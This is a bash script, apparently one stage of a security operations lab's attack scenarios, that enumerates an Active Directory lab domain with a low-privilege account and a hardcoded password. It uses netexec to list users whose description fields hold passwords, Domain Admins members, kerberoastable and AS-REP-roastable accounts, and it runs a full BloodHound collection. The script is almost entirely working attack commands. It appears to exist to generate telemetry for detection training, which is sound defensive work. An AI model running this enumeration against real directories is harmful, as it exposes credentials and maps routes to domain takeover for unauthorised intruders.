#!/bin/bash
# Phase 4 step 4 — AD enumeration with one low-privilege account (temp.contractor from step 3)
#   T1087.002 Account Discovery: Domain Account, T1069.002 Domain Groups,
#   T1552 Unsecured Credentials (passwords in the description field), T1482 Domain Trust Discovery
# Any domain user can read almost the whole directory over LDAP. BloodHound turns that into
# attack paths (who can become Domain Admin, how).
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/04-ad-enum.sh
set -u
cd /home/kali
U='temp.contractor'; P='Welcome1!'; D='soclab.internal'; DC=10.10.10.10
echo "== start $(date -u +%FT%TZ)"
echo "== users with a description (admins love writing passwords there)"
netexec ldap $DC -u "$U" -p "$P" --users </dev/null 2>/dev/null | awk '/LDAP/ && NF>8' | grep -iE "pass|pwd|mật khẩu|initial" | sed -E 's/[[:space:]]+/ /g' | cut -d' ' -f5-
echo "== Domain Admins members"
netexec ldap $DC -u "$U" -p "$P" --groups "Domain Admins" </dev/null 2>/dev/null | grep -vE "^\s*$|\[\*\]|\[\+\]" | awk '{print $NF}'
echo "== kerberoastable accounts (have an SPN)"
netexec ldap $DC -u "$U" -p "$P" --kerberoasting /dev/null </dev/null 2>/dev/null | grep -oE "sAMAccountName: [^ ]+|ServicePrincipalName: [^ ]+" | paste - - 
echo "== accounts without Kerberos pre-auth"
netexec ldap $DC -u "$U" -p "$P" --asreproast /dev/null </dev/null 2>/dev/null | grep -oE '\$krb5asrep\$23\$[^@]+' | cut -d'$' -f4
echo "== BloodHound collection (all methods)"
mkdir -p bh && cd bh && bloodhound-python -d $D -u "$U" -p "$P" -ns $DC -dc dc01.$D -c All --zip </dev/null 2>&1 | grep -E "Found|Done|ERROR|Compressing" | tail -6
ls -la *.zip 2>/dev/null | awk '{print $5, $NF}'
echo "== end $(date -u +%FT%TZ)"
